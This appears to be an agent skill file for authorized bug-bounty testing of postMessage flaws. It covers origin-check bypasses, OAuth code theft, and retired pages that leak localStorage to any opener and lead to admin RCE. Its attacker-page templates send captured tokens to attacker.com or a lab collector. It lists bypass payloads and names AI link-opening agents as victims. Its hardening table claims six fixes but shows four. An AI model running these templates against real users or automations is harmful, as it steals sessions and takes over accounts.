---
name: postmessage-security
category: vulnerabilities
aliases: ["postmessage-security"]
description: "postMessage origin validation bypass, message handler injection, cross-origin data exfiltration, and retired pages that dump localStorage to whatever window.opener opened them, with the session replay chain from account takeover to a privileged maintenance feature."
depends_on: [xss]
---

# postMessage Security

Cross-window messaging attack surface: origin validation bypass, handler injection, OAuth token theft via postMessage, and cross-origin data exfiltration. Covers `window.postMessage`, `window.opener`, `window.parent`, `BroadcastChannel`, and iframe bridge patterns.

## Discovery Signals

| Signal | Where to Look | What It Indicates |
|--------|--------------|-------------------|
| `addEventListener("message"` or `onmessage =` | JS bundles, inline scripts | postMessage handler exists; audit origin check and data sinks |
| `postMessage(` with `"*"` as targetOrigin | JS bundles, SDK scripts | Broadcast to any origin; sensitive data leak if payload contains tokens/URLs |
| `event.origin` absent inside message handler | Handler function body | No origin gate; any window can send messages to this handler |
| `event.source === window.opener` without `event.origin` | Handler guards | Source-only check; attacker becomes opener via `window.open` |
| `.endsWith(`, `.startsWith(`, `.indexOf(`, `.includes(` near `event.origin` | Origin validation logic | String comparison anti-pattern; bypassable via domain crafting |
| `.search(` used on origin/host strings | SDK origin validation | Implicit RegExp coercion; `.` in attacker domain becomes wildcard |
| `?parentOrigin=` or `?parent=` or `?host=` in iframe URLs | URL parameters on cross-origin iframes | Self-declared origin; attacker controls the trust anchor |
| `window.opener` references without `noopener` | Link tags, `window.open` calls | Tab-nabbing and opener-based message injection surface |
| `window.opener.postMessage` carrying `JSON.stringify(window.localStorage)` | Archived or unlinked pages, old bundles | Storage oracle: any opener receives the full dump on load |
| `gapi`, `proxy.html`, `bridge`, `XDFrame` in iframe URLs | DOM inspection, network tab | Cross-origin RPC proxy; high-value first-party auth bridge |
| OAuth callback with `postMessage` to opener | OAuth redirect pages, SSO flows | Token/code delivery via postMessage; audit targetOrigin |
| `$.ajax(` or `eval(` or `innerHTML` consuming `event.data` | Handler data flow to sinks | Direct XSS or SSRF primitive via message injection |
| Third-party widget scripts (Marketo, Drift, HubSpot, Intercom) | Script tags, network resources | Known-vulnerable postMessage handler libraries propagated across sites |

## Attack Surface

**Receiver-side handlers** (target accepts messages):
- `window.addEventListener("message", handler)` -- the primary surface
- `$(window).on("message", handler)` -- jQuery variant
- `window.onmessage = handler` -- legacy assignment
- `self.onmessage` in workers/service workers

**Sender-side calls** (target broadcasts data):
- `window.postMessage(data, targetOrigin)` -- wildcard `"*"` leaks to any opener/parent
- `window.opener.postMessage(data, origin)` -- OAuth popup-to-opener flow
- `window.parent.postMessage(data, origin)` -- iframe-to-parent communication
- `frames[n].postMessage(data, origin)` -- parent-to-iframe communication

**Cross-window references**:
- `window.opener` -- accessible when opened via `window.open` without `noopener`
- `window.parent` / `window.top` -- accessible from iframes (SOP restricts reads, not postMessage)
- `window.frames[n]` / `window.frames["name"]` -- positional and named frame access
- `BroadcastChannel` -- same-origin broadcast; XSS on any same-origin page can listen

## High-Value Targets

- OAuth callback pages using `postMessage` to return `code`/`access_token` to opener
- SSO/login bridge iframes (`/bridge`, `/auth/iframe`, SDK proxy pages)
- Google `gapi` proxy iframes (`clients6.google.com/static/proxy.html`)
- Payment gateway iframes (Stripe, Adyen, Braintree postMessage bridges)
- Checkout/payment pages accepting postMessage commands from merchant iframes
- Admin panels with embedded app iframes using postMessage API
- Third-party form widgets (Marketo `XDFrame`, HubSpot, Typeform)
- Chrome extension internal pages communicating via `postMessage`
- Web IDE extension host iframes (`webWorkerExtensionHostIframe.html` in Code OSS)
- Retired or unlinked same-origin pages that still render without authentication (archive leads; see Retired Pages as a Storage Oracle)

## Origin Validation Bypass Matrix

| Validation Pattern | Bypass Technique | Example Payload (attacker domain) |
|-------------------|-----------------|----------------------------------|
| No `event.origin` check | Send from any window | Any attacker page; `window.open(target)` then `postMessage` |
| `origin.endsWith("target.com")` | Path suffix: put allowed host in URL path | `https://evil.com/target.com` ($1M Google bounty) |
| `origin.startsWith("https://target.com")` | Subdomain prefix on attacker domain | `https://target.com.evil.com` |
| `origin.indexOf("target.com") !== -1` | Substring match via attacker subdomain | `https://target.com.evil.com` or `https://eviltarget.com` |
| `origin.includes("target.com")` | Same as indexOf | `https://not-target.com.evil.com` |
| `origin.match(/target\.com/)` (no anchors) | Regex without `^`/`$`; substring match | `https://eviltarget.com.evil.com` |
| `origin.match(/target.com/)` (unescaped dot) | `.` matches any char | `https://targetXcom.evil.com` |
| `"trusted.com".search(event.origin)` | Implicit RegExp coercion; `.` = wildcard | Register `d.gits.co` to match `digits.com` (Twitter Digits ATO) |
| `event.source === window.opener` only | Become opener via `window.open` | Attacker page opens target; is now `window.opener` |
| Referer header as trust anchor | Suppress Referer via `<meta name="referrer" content="no-referrer">` | Empty Referer fails open; bridge returns credentials |
| `?parentOrigin=` URL parameter | Self-declared origin in iframe URL | `iframe.src="target/page?parentOrigin=https://evil.com"` (Google IDX $22.5K) |
| `?parent=` URL parameter on proxy | Attacker-claimed parent in proxy URL | `proxy.html?usegapi=1&parent=https://evil.com` ($313K Google Keep) |
| `null` origin check (sandbox/data URI) | `<iframe sandbox="allow-scripts" src="data:text/html,...">` | Origin is `null`; passes `origin === "null"` |
| `allowedOrigins.some(o => origin.includes(o))` | Any allowed string as substring in attacker domain | `https://allowed-origin.evil.com` |

## Message Handler Vulnerability Patterns

| Pattern | Vulnerability | Impact |
|---------|-------------|--------|
| `eval(event.data)` or `Function(event.data)()` | Direct code execution | XSS; full origin takeover |
| `element.innerHTML = event.data.html` | HTML injection sink | XSS via `<img onerror>`, `<svg onload>` |
| `location.href = event.data.url` | Navigation to `javascript:` URI | XSS via `javascript:alert(1)` |
| `$.ajax(event.data.ajaxParams)` | Arbitrary jQuery AJAX with `dataType:"jsonp"` | JSONP-as-XSS; attacker URL becomes script tag ($0 H1 chain) |
| `history.pushState(null, "", event.data.path)` | SPA router path injection | Navigate admin to attacker-controlled route ($500 Shopify) |
| `iframe.src = event.data.src` | Frame navigation to `javascript:` / `data:` URI | XSS in parent origin ($500K Gmail) |
| `localStorage.setItem(event.data.key, event.data.value)` | Storage overwrite | Session fixation, config poisoning |
| `document.cookie = event.data.cookie` | Cookie injection | CSRF token override, session manipulation |
| `ga.apply(null, event.data.calls)` | Google Analytics command queue abuse | Cookie read/write via `cookieName` injection ($1.6K Shopify) |
| `window.opener.postMessage(location.href, "*")` | Broadcast full URL to any opener | OAuth code/token in URL leaked to attacker |

## targetOrigin Exploitation

| Misconfiguration | Attack | Example |
|-----------------|--------|---------|
| `postMessage(data, "*")` | Any opener/parent reads sensitive data | OAuth success page broadcasts `code` to attacker opener ($0 Semrush) |
| `postMessage(data, state.origin)` where state is attacker-controlled | Derive targetOrigin from user input | `state.origin = "https://evil.com/target.com"` passes `endsWith` ($1M Google) |
| `postMessage(data, event.origin)` reflecting sender | Echo-back leaks data to any sender | Proxy reflects response to whoever asked |
| `postMessage(response, parent_param)` from URL parameter | Self-claimed parent receives the response | `?parent=https://evil.com` on gapi proxy ($313K Google Keep) |
| `postMessage(data, registeredDomain)` but no embedder check | Bridge sends to registered domain but anyone can embed iframe | Digits bridge: no check that embedder matches registered host (Twitter ATO) |
| Same-origin assumption in nested frames | Navigate nested frame to `about:blank` (inherits attacker origin) | `about:blank` hijacks postMessage channel ($3.1K Google Drive ext) |

## Cross-Window Communication Attacks

**window.opener exploitation**:
- Open target via `window.open(targetURL)` -- attacker page becomes `window.opener`
- Handlers trusting `event.source === window.opener` accept attacker messages
- Tab-nabbing: `window.opener.location = "https://phishing-clone.com"` replaces original tab
- Mitigation bypass: `rel="noopener"` prevents this; test all link/redirect paths for missing `noopener`

**window.parent / iframe attacks**:
- Embed target in iframe; parent sends messages to `contentWindow`
- Frame-tree redirection: navigate a nested iframe to redirect postMessage traffic
- Positional frame access: `window.frames[0]` works even when frame names are randomized

**Named window targeting**:
- `window.open(url, "knownName")` gets handle to existing window by name
- SPA windows with predictable names (e.g., `"checkout"`, `"login"`) can be targeted

**BroadcastChannel**:
- Same-origin broadcast; XSS on any subdomain page can listen to all channels
- Often used for tab synchronization (auth state, cart updates)

## Retired Pages as a Storage Oracle

The usual postMessage finding leaks data from the page that *receives* a message, or from an auth window that returns a code to its opener. This class runs the other way: the vulnerable page is the **sender**, it is **same-origin with the session**, and it volunteers its own origin's storage to whichever window opened it. One click, or one link-opening automation, turns into account takeover.

**The bug shape**:

- A function runs on page load (or on a timer, or on a button nobody uses any more) and serializes the entire `window.localStorage`.
- It calls `window.opener.postMessage(payload, "*")` -- wildcard targetOrigin, no check that an opener exists, no check that the opener is the app itself, no allowlist, no shared secret.
- The payload is the whole storage, not one field. Observed shape in the research (the field names are app-specific; the shape is the grep target):

```javascript
window.opener.postMessage({
  eventName: "externalStorageData",
  method: "sendStorageData",
  data: { localStorageData: JSON.parse(JSON.stringify(window.localStorage)) }
}, "*");
```

- The current app writes the auth token into localStorage after login, so the retired page hands the session token to its opener.

**Why this is the inverse of the OAuth code leak**: an OAuth callback leaks the flow secret to an opener the flow expects. A retired page leaks *everything the origin stores* to any opener, including a token the app itself put there. There is no flow to hijack; the page is not supposed to be reachable at all.

**Why receiver-side origin checks do nothing**: `targetOrigin: "*"` is a sender-side setting. The browser delivers the message to the opener window whatever its origin is, and the receiving code is the attacker's listener, not the target's handler. No `event.origin` gate inside the target can stop a secret the target chooses to broadcast. Receiver checks harden message handling; they do not harden message emission. Only the sender's exact `targetOrigin` and an explicit opener contract do that.

**Why the page being unauthenticated matters**:

- No credential is needed to discover or test it; a tester with no account can reach the page.
- It renders for anyone, so it can be opened at any time, from any browser, including an automated one.
- It is not linked from the current UI, so no functional test, crawl or QA pass walks it; it survives because nothing points at it.
- It is still same-origin with the current app, so it reads the localStorage that the current app's login populated.

**Discovery through the archive skill**: enumerate historical URLs, keep app-looking paths that the live UI no longer links, then lint their archived HTML and JS for the sender pattern. The full sweep procedure (parameters, paging, dedup, budget, fallbacks) lives in `recon-archive-intel`; do not re-derive it here. The research called the CDX API directly:

```bash
CDX='https://web.archive.org/cdx/search/cdx'
curl -s "${CDX}?url=site.redacted/*&output=text&fl=original&collapse=urlkey" | sort -u
```

Then keep paths that look like application machinery rather than marketing: `/shell_*`, `/feeder*`, `/admin*`, `/internal*`, `/legacy*`, `/diagnostics*`, `/maintenance*`, `/backup*`, versioned API roots, and any filename carrying a version or build tag. Fetch each retained URL and grep the body and its script tags for `window.opener`, `postMessage`, `localStorage`, `sessionStorage`, `document.cookie`. The platform path is archived-URL discovery with `recon_run` (source `wayback`, then `commoncrawl`; `urlscan` adds the rendered DOM and the network log), JS extraction with `js_pipeline` over the archived bundles, and recorded-traffic lookup with `traffic_search` + `traffic_get` + `traffic_blob` when the bundle was already captured. `service_intel` providers cover domains where CDX coverage is thin.

**Liveness check in a clean profile**: open the candidate URL in `browser_session` with a fresh profile that has no cookies and no storage for the target. Record exactly what happens:

| Observation | Meaning |
|---|---|
| Redirect to the login screen, 401, or an empty shell | Authenticated page; needs a session, lower priority |
| Renders a working UI with no login, no session check, no 401 | Unauthenticated page; the interesting case |
| Renders but does nothing on load and has no opener reference in its bundle | Dead page, not a storage oracle |
| Renders and posts storage to `window.opener` on load | Storage oracle confirmed; go to the PoC |

A rendering page is not yet a finding. The page must *act*: the sender must run and the message must be observable.

**Test procedure with a minimal attacker page** (own account only):

1. Log in to the target with your own test account in the test profile, so the target origin holds a session token in localStorage.
2. Serve one HTML file from an origin you control. A lab origin is fine; it only needs to run JavaScript.
3. Open the attacker page in the same profile; it opens the retired page as a popup.
4. Read the message on the attacker page and send it to your collector. Only the opener holds a reference to the popup, so whoever calls `window.open` is the opener and receives the message -- the attacker page needs no relationship with the target beyond opening a URL.

One-file PoC:

```html
<!-- opener-disclosure PoC: runs in YOUR browser, with YOUR account -->
<script>
const COLLECT = "https://lab.example/collect";
window.addEventListener("message", (e) => {
  fetch(COLLECT, {
    method: "POST",
    mode: "no-cors",
    body: JSON.stringify({ origin: e.origin, data: e.data })
  });
});
window.open("https://target.example/shell_inder/feeder175.html");
</script>
```

For captured evidence, replace the webhook with the platform collaborator: `oob_create` a channel, put the dump (or its sha256, with the dump kept in the lab) into the request, and read it back with `oob_hits`. Drive the test with `browser_session` so the popup, the request and the message are attributable to your run, and later bind the HTTP exchange to the finding with `bind_finding_traffic`.

**Why the popup must run in the victim's browser**: localStorage is per origin, not per tab and not per request. The retired page reads the storage of its own origin inside the browser that loaded it. Your own browser only holds your own session, which is why the test is safe: it proves the primitive with your account. Impact comes from getting a privileged browser to load the URL -- see the victim model below.

**Proof requirements** (a partial dump is not proof):

- A `message` event on the attacker page whose payload contains the token field the app issued to **your own test account** in that run, at a stated key path (for example `data.localStorageData.<token key>`).
- The message origin is the target origin and the popup URL is the retired URL you discovered.
- The same URL in a clean profile shows no login redirect and no session check.
- Redact the token value in the report: keep the key name, the length and at most the first four characters; replace the rest with `[redacted]`.
- Record the negatives: an empty message, a message carrying only UI preferences, or a dump from a profile without the target session is **not** a finding.
- A token in your own dump is not yet a usable credential; the replay section below defines that bar.

## Victim Model, Including Automation

The primitive needs one thing: a browser that already has a logged-in session at the target origin with a readable token in storage, and that loads the retired URL. Who owns that browser decides severity, feasibility and authorization.

| Victim class | How the URL reaches the browser | What is needed to test |
|---|---|---|
| Human click | A link the person decides to open | Program authorization for social engineering; a consenting internal test account, never a real employee on your own initiative |
| Human click on a lookalike lure | Email, chat or ticket notification shaped like a product notice | Explicit written program authorization; this is phishing, not testing |
| Automated link opener | AI support inbox, ticket triage agent, chatops bot, link unfurl with a real browser, "open in browser" admin automation | Program authorization or a program-provided automation; otherwise do not target it |
| Your own browser | You open the page yourself with your own session | Always allowed inside the program's scope; the default test |

**Automation is the multiplier, not a shortcut.** A support or triage agent that opens links in a real browser runs with a live session in that profile -- often an operator's or a service account's -- and follows the URL without judgment. The research reached an admin session in under two seconds this way. Keep the distinction: an unfurler that only performs an HTTP GET and parses HTML never executes the bundle, so the postMessage never fires. The class that matters is a browser agent that opens a real window with a real origin and a real session. Whether a given inbox is such an agent is an inference to verify, not an assumption to state.

**Authorization rules** (record the basis, do not infer it):

- Test the primitive only with your own account, a program-provided test account, or explicit written program authorization.
- Do not send unsolicited phishing email to humans, and do not send test mail to a vendor's support desk on your own initiative. A support desk is staffed, and a mailbox that opens links is an automation; probing either is still targeting a vendor system.
- If the program forbids social engineering, or does not explicitly allow it: test only the machine-facing behavior. Open the page yourself with your own session, show that the opener receives a full storage dump, and report the primitive with its ATO impact rationale -- what a privileged opener would receive and what the token unlocks. Do not exercise the human or automation delivery path.
- Record the policy basis in the finding: the program handle, the scope facts from `program_intel`, the policy section or URL you read the clause in, and the clause itself. `program_intel` returns scope, payout and history facts but deliberately not the policy text, so quote the policy from the program page. State exactly which victim path you exercised and which you did not.

**Preconditions that change feasibility**:

- Popup handling: the victim browser must allow the popup opened by the attacker page. Popup blockers, `Cross-Origin-Opener-Policy` on the retired page, or an automation that opens the URL in a fresh top-level tab can drop the opener reference and the attack fails closed.
- Session shape: the token must be readable by that origin's script (localStorage, sessionStorage, or a non-HttpOnly cookie). An HttpOnly session cookie defeats the storage dump even when the message is delivered.
- Privilege: an operator or admin session is what turns the primitive into RCE; a plain user session caps impact at that user's data. Map the victim population before claiming admin impact.

**Out of scope for this skill**: building or sending lures, credential-harvesting pages, mailing lists, and any delivery to real employees without written approval. This skill covers the primitive, an own-account or consenting test, and the reporting bar.

## From Storage Theft to Account Takeover to RCE

A storage dump is a credential. Treat replay as a separate, authorized step: same program, same scope, your own or a program-provided account, and a lab profile you control.

**Replay**:

1. Take the key/value pairs from the dump and separate the auth keys from UI state. Look for names carrying `token`, `auth`, `jwt`, `session`, `id_token`, `refresh` or `access`; read the app's login code in the `js_pipeline` output to learn exactly what it writes and what it reads back.
2. Open a clean `browser_session` profile, navigate to the target origin, and write the values with `localStorage.setItem(key, value)` on that origin using the approval-gated browser evaluate tool (or the devtools console when you drive the browser yourself). Storage is origin-scoped: writing from another origin or another host fills the wrong jar.
3. Reload and check that the UI renders as the victim account. Do not stop at "the header shows the victim's name": confirm the session is accepted, not merely displayed.
4. Confirm it survives the normal checks: a refresh, a direct deep link to the admin route, and one authenticated API call whose request shape you can see with `traffic_search`. No password, no MFA prompt, no re-authentication.
5. If anything asks for a re-auth or a fresh token, that is step-up authentication working; record it and adjust severity instead of trying to bypass it.

**What to look for in an admin console** (one session, then one privileged action):

| Surface | Why it is the escalation |
|---|---|
| Remote diagnostics, command runner, shell, "run on node" | Commands execute on backend hosts, often as root: direct RCE |
| Maintenance mode, service restart, deploy or rollback | Availability and code-path control |
| Backup and restore, export and import | Whole-dataset read or write |
| Tenant admin, user management, impersonation | Lateral account takeover and customer data |
| Job scheduler, webhooks, integrations | Persistence and outbound data flow |
| Feature flags, secrets and config screens | Credential and behavior control |

**Step-up check**: attempt one privileged action and watch for a gate -- a password re-prompt, an MFA challenge, a fresh short-lived token, an approval queue, or a separate elevated session. Record the response code and the UI state. Any gate changes the severity story: the stolen session is still ATO, but it is not one-click RCE. Absence of a gate, plus no rate limit and no audit entry, is what makes the chain critical. Ask also whether the action is logged: an audit line naming the actor, the node and the command is a control; silence is not.

**Evidence bar** (non-negotiable):

- Lab browser profile you created; own account or a program-provided account; no real employee session.
- Non-destructive commands only, in this order: `whoami`, then `id`, then `hostname`. One directory listing (`pwd` plus one `ls -la`) is acceptable to place the host; nothing else.
- Do not dump environment variables, secrets, keys, databases, backups or customer records. If a command incidentally returns a secret or customer data: stop, do not use it, do not copy it, and report only that the access exists.
- Redact customer data and anything identifying a real person or tenant. Host and node names may be truncated after the region and role token (for example `eu1-node-01.prod` keeps the region and the role and can lose the account id).
- Stop once execution is proven: no persistence, no new accounts, no scheduled jobs, no web shell, no reverse shell. The research reached a reverse shell and backend secrets; read that as impact evidence, not as a to-do. Reproducing it is out of scope here.
- Write the chain as the sequence you actually executed, one step per evidence line, with `report_finding`, `bind_finding_traffic` and the token redacted. Do not claim the RCE from a console screenshot alone: the command output is the proof, the console rendering is context.
- Record the primitive with `record_fact`, and use `chain-building` to check the chain shape before writing the report.

**Inference and out-of-scope notes**:

- The vendor is redacted in the public research and the route names, UI strings and storage keys are app-specific; map them per target instead of transcribing them.
- The research's root execution, the under-two-second admin takeover and the reverse shell are the published narrative. What this skill asks you to reproduce is one token, one replay and one non-destructive command.
- If the target is production-critical (physical access control, medical, financial, industrial control), stop at the first proven step and report immediately; do not run commands against machinery that can affect people or safety.

## OAuth / SSO via postMessage

| Pattern | Vulnerability | Impact |
|---------|-------------|--------|
| Popup flow: `window.opener.postMessage({code}, "*")` | Wildcard targetOrigin leaks auth code to any opener | OAuth code theft; exchange for access_token |
| Structured `state` parameter (`{ticket, origin}`) used as config | `state.origin` controls targetOrigin of response postMessage | Attacker-controlled origin receives auth code ($1M Google) |
| Browser extension OAuth via postMessage | Extension `client_secret` extractable + wildcard postMessage | Full token theft; extension secrets are public |
| SSO bridge iframe (`/bridge?app_key=X&host=Y`) | Bridge validates `host` param, not actual embedder origin | Any page embeds bridge, steals credentials (Twitter Digits) |
| Silent re-authorization (user previously approved app) | No consent dialog; popup auto-completes | Zero-click code theft for returning users |
| `redirect_uri` on domain with XSS | XSS reads `location.hash` containing `#access_token=` | Implicit flow token theft via DOM access |
| Token in URL fragment after redirect | `window.opener` or `window.parent` reads `location.hash` | Cross-origin token exfiltration via opener reference |
| iframe-based token exchange | Parent reads token from iframe via postMessage response | Attacker parent receives token if origin check is weak |

## Defense-Bypass Pairs

| Defense | Bypass | Report Reference |
|---------|--------|-----------------|
| `endsWith` allowlist for origin | Attacker domain path contains allowed suffix | $1M Google Gemini Code Assist |
| `String.search(origin)` for validation | Implicit RegExp coercion; `.` = wildcard | Twitter Digits ATO |
| `Math.random()` channel name as auth | Predict via seed recovery or leak via `postMessage("*")` | $500K Gmail XSS |
| CSP `script-src` blocking `javascript:` nav | Use IE11/legacy Edge (no CSP) or phishing via `401` basic-auth prompt | $500 HackerOne Marketo |
| `X-Frame-Options: SAMEORIGIN` on parent | Nested iframe (Hangouts) lacks XFO; redirect it to attacker content | $500K Gmail frame-tree pivot |
| Patch for specific message type | Sibling handler in same dispatch retains bug | $500 Shopify Modal.initialize |
| URL scheme denylist (`javascript:`, `data:`) | Custom scheme `abc:` + path traversal + SPA router confusion | $500 Shopify pushState bypass |
| `encodeURI()` on postMessage data field | Encoding removed in later version (regression) | Automattic Jetpack Likes chain |

## Testing Methodology

**Step 1: Enumerate handlers**
```javascript
// Inject in browser console to log all incoming messages
window.addEventListener("message", e => {
  console.log("PM:", {origin: e.origin, data: e.data, source: e.source?.location?.href});
});
```
Search JS bundles for: `addEventListener('message'`, `addEventListener("message"`, `onmessage`, `$(window).on("message"`.

**Step 2: Audit each handler**

For every handler found, answer five questions:
1. Is `event.origin` checked? Against what? (exact match, regex, string method)
2. Is `event.source` checked? (`source === window.opener` is insufficient alone)
3. Is `event.data` type-checked before use? (structured clone vs raw string)
4. Where does `event.data` flow? (trace to sinks: innerHTML, eval, location, $.ajax, iframe.src)
5. Is there a shared secret? If so, is it cryptographically random and not broadcast with `"*"`?

**Step 3: Audit each sender**

For every `postMessage` call found:
1. What is the `targetOrigin`? (`"*"` = broadcast to everyone)
2. What data is in the payload? (does it contain URLs with tokens, codes, or session data?)
3. Where does `targetOrigin` come from? (hardcoded, URL parameter, `event.origin` reflection, `state` field)
4. Who is the opener at delivery time, and does the sender care? A sender that posts a storage dump to `window.opener` with `"*"` is the highest-value variant; test it with Step 8.

**Step 4: Test origin bypass**

```javascript
// Attacker page template
const target = window.open("https://target.com/vulnerable-page");
setTimeout(() => {
  target.postMessage({type: "expected_type", payload: "ATTACKER_DATA"}, "*");
}, 2000);
window.addEventListener("message", e => {
  // Capture any response from target
  fetch("https://attacker.com/log?data=" + encodeURIComponent(JSON.stringify(e.data)));
});
```

**Step 5: Test iframe bridge pattern**
```html
<!-- Attacker page embeds target's proxy/bridge iframe -->
<iframe id="bridge" src="https://target.com/proxy.html?parent=https://attacker.com"></iframe>
<script>
  bridge.onload = () => {
    bridge.contentWindow.postMessage({action: "getData", auth: "1p"}, "*");
  };
  window.addEventListener("message", e => {
    // Capture bridge response
    fetch("https://attacker.com/log", {method: "POST", body: JSON.stringify(e.data)});
  });
</script>
```

**Step 6: Test OAuth postMessage flow**
```javascript
// Open OAuth flow, intercept code via postMessage
const authWin = window.open("https://target.com/oauth/authorize?client_id=X&redirect_uri=...");
window.addEventListener("message", e => {
  // If target's callback uses postMessage("*") to return code/token
  if (e.data?.code || e.data?.access_token || e.data?.url?.includes("code=")) {
    fetch("https://attacker.com/steal?data=" + encodeURIComponent(JSON.stringify(e.data)));
  }
});
```

**Step 7: Review retired and archived pages**

1. Enumerate historical URLs for every in-scope host: `recon_run` with source `wayback`, then `commoncrawl`, and `urlscan` for the rendered DOM and network log. The sweep, paging and dedup procedure is in `recon-archive-intel`.
2. Filter to application machinery: `/shell_*`, `/feeder*`, `/internal*`, `/legacy*`, `/admin*`, `/diagnostics*`, `/maintenance*`, `/backup*`, versioned API roots, files carrying version or build tags.
3. Fetch each candidate's HTML and bundles, extract with `js_pipeline`, and grep for `window.opener`, `postMessage`, `localStorage`, `sessionStorage`, `document.cookie`.
4. Liveness-check every hit in a clean `browser_session` profile with no cookies: redirect, 401, or full render? Add the rendered unauthenticated ones with `insert_assets` and record the check with `record_fact`.

**Step 8: Test opener disclosure**

For every page whose bundle posts to `window.opener`, answer four questions before testing:

1. **What is in the payload?** The whole `localStorage`/`sessionStorage` dump, or one benign field? Only a dump of credential-bearing storage is high value.
2. **Who is the opener?** Does the code check any property of `window.opener` (origin, name, an app-specific handshake), or does it post unconditionally to whatever opened it?
3. **Is there a storage dump at all?** Look for `JSON.stringify` over `window.localStorage`, spread or `Object.entries` over storage, and `document.cookie`. A page that posts one UI preference is not a storage oracle.
4. **Is the page authenticated?** In a clean profile: a login redirect or 401 means the page needs a session; a full render means anyone can open it. Unauthenticated plus a storage dump is the finding.

Then run the one-file PoC with your own account, capture the message, and record the key path and the redacted token as described in **Retired Pages as a Storage Oracle**.

## Validation

| Check | Pass Criteria | Fail Action |
|-------|--------------|-------------|
| Handler has no `event.origin` check | Attacker page message is processed | Confirmed: DOM XSS, data leak, or state manipulation depending on sink |
| Handler origin check uses string method | Crafted domain passes check | Confirmed: origin bypass; escalate to full exploitation |
| `postMessage("*")` sends sensitive data | Attacker opener/parent receives tokens/codes/URLs | Confirmed: data exfiltration |
| `targetOrigin` derived from user input | Manipulated input directs data to attacker | Confirmed: targeted data theft |
| Handler feeds data to DOM sink | Payload executes in target origin | Confirmed: XSS |
| Bridge iframe accepts arbitrary parent | Attacker page issues authenticated API calls | Confirmed: first-party auth proxy abuse |
| OAuth popup leaks code via postMessage | Attacker opener captures authorization code | Confirmed: OAuth code theft |

## False Positives

| Scenario | Why It Fails | Disposition |
|----------|-------------|-------------|
| Handler checks `event.origin === "https://exact.domain.com"` | Exact string match is not bypassable | Not vulnerable (unless XSS on allowed origin) |
| `postMessage` sends non-sensitive static data | No tokens/codes/PII in payload | Informational only |
| Handler uses structured clone that strips functions | Cannot inject executable code via postMessage | Sink analysis still needed for HTML/URL injection |
| CSP blocks `javascript:` navigation in all browsers | XSS via navigation sink is mitigated | Note: CSP is defense-in-depth, not root fix; report with caveat |
| `rel="noopener"` on all external links | `window.opener` is null; opener-based attacks fail | Verify ALL link paths, not just main navigation |
| Handler validates data schema strictly before use | Malformed messages rejected before reaching sink | Not vulnerable if schema validation is complete |

## Impact

| Scenario | Severity | Condition |
|----------|----------|-----------|
| XSS via postMessage on auth domain | Critical | No origin check + DOM sink (innerHTML, eval, iframe.src) |
| OAuth code/token theft via `postMessage("*")` | Critical | Auth flow uses postMessage to return code to opener |
| First-party auth proxy abuse (gapi-style) | Critical | Proxy accepts arbitrary parent; returns user data |
| Cookie read/write via library API abuse | High | postMessage controls GA/analytics command queue |
| SPA router manipulation via pushState/replaceState | High | Path injection loads attacker-controlled routes |
| Tab-nabbing via `window.opener` | Medium | Missing `noopener`; attacker replaces original tab |
| Content spoofing in widget/chat | Medium | Handler renders attacker content without origin check |
| localStorage/sessionStorage overwrite | Medium | Session fixation or config poisoning |
| Retired unauthenticated page dumps localStorage to any opener | Critical | Archived page runs a full storage dump on load with `targetOrigin "*"`; the attacker opener receives the session token |
| Stolen localStorage session replayed into an admin console | Critical | Token accepted as the session, with no device binding, no MFA and no re-authentication |
| Privileged maintenance feature reachable with a replayed session | Critical | Remote diagnostics or command runner runs with host privileges and has no step-up auth, rate limit or audit trail |

## Chain Patterns

| Chain | Steps | Max Bounty Seen |
|-------|-------|-----------------|
| postMessage handler + no origin check -> DOM XSS -> session hijack | 1. Send message from attacker page 2. Handler injects into innerHTML/eval 3. Steal cookies/tokens | $500K (Gmail) |
| OAuth popup + `postMessage("*")` -> code theft -> ATO | 1. Open OAuth flow 2. Intercept code via opener listener 3. Exchange code for token | $1M (Google Gemini) |
| postMessage proxy + self-claimed parent -> first-party data theft | 1. Embed proxy iframe with `?parent=attacker` 2. Issue authenticated API calls 3. Receive user data | $313K (Google Keep) |
| XSS on allowed origin -> forge postMessage -> XSS on high-value target | 1. Find XSS on widget domain 2. Send postMessage that passes origin check 3. Trigger XSS on main domain | $0 disclosed (Automattic/Jetpack) |
| postMessage + `$.ajax({dataType:"jsonp"})` -> JSONP RCE -> data theft | 1. Send message with ajaxParams 2. jQuery loads attacker JSONP 3. JS executes in iframe origin | $0 disclosed (HackerOne/Marketo) |
| Structured OAuth `state` + `endsWith` bypass -> code theft | 1. Craft `state.origin` ending in allowed host 2. Callback sends code to attacker origin | $1M (Google Gemini) |
| postMessage + GA command queue -> cookie injection -> session fixation | 1. Send analytics commands via postMessage 2. Inject cookies via `cookieName` 3. Override CSRF tokens | $1.6K (Shopify) |
| Sibling handler enumeration + scheme confusion -> admin XSS | 1. Find patched handler 2. Test sibling handlers 3. Use custom scheme (`abc:`) to bypass denylist | $500 (Shopify) |
| Retired page + opener storage dump -> session replay -> admin console -> RCE | 1. Find an unauthenticated archived page that posts its storage to `window.opener` 2. Open it from an attacker page and capture the dump 3. Replay the token in a lab profile 4. Reach the admin console 5. Prove one privileged non-destructive command | No figure published |
| Retired page storage dump -> automated link-opening agent -> admin ATO | 1. Identify a browser automation that opens links with a live privileged session 2. Deliver the retired URL through a program-authorized channel 3. Capture the opener dump 4. Replay and confirm the role | No figure published |

## Hardening-to-Test Mapping

Six fixes from the research, and the exact test that shows each one missing or present. A retest passes only when all six pass; a receiver-side origin check alone does not fix rows 1, 3, 4 or 6.

| Hardening | Present looks like | Test that proves it |
|---|---|---|
| Exact `targetOrigin` on every sender | `postMessage(payload, "https://app.example.com")`, the origin taken from server config, never `"*"` | Open the sender from an attacker origin; no message arrives. In the bundle, confirm an exact-origin literal and no wildcard on any call that carries data |
| `event.origin` allowlist, exact match | Handler compares the full origin to an allowlist and rejects before touching data | Send from `https://app.example.com.evil.test` and `https://evil.test/app.example.com`; both must be ignored. Confirm the code does not use `endsWith`, `includes`, `startsWith` or `search` |
| Session tokens out of localStorage | Session in `HttpOnly` `Secure` `SameSite` cookies, or memory plus a refresh cookie | On the target origin, `document.cookie` does not expose the session and `Object.keys(localStorage)` has no token key; a retired-page dump, if one still exists, carries no credential |
| `COOP` and `frame-ancestors` | `Cross-Origin-Opener-Policy: same-origin` on the app, plus a CSP `frame-ancestors` allowlist | From an attacker page, `window.open(retiredURL)` and check that `popup.opener` is null or the reference is severed and no message arrives. Response headers show both controls |
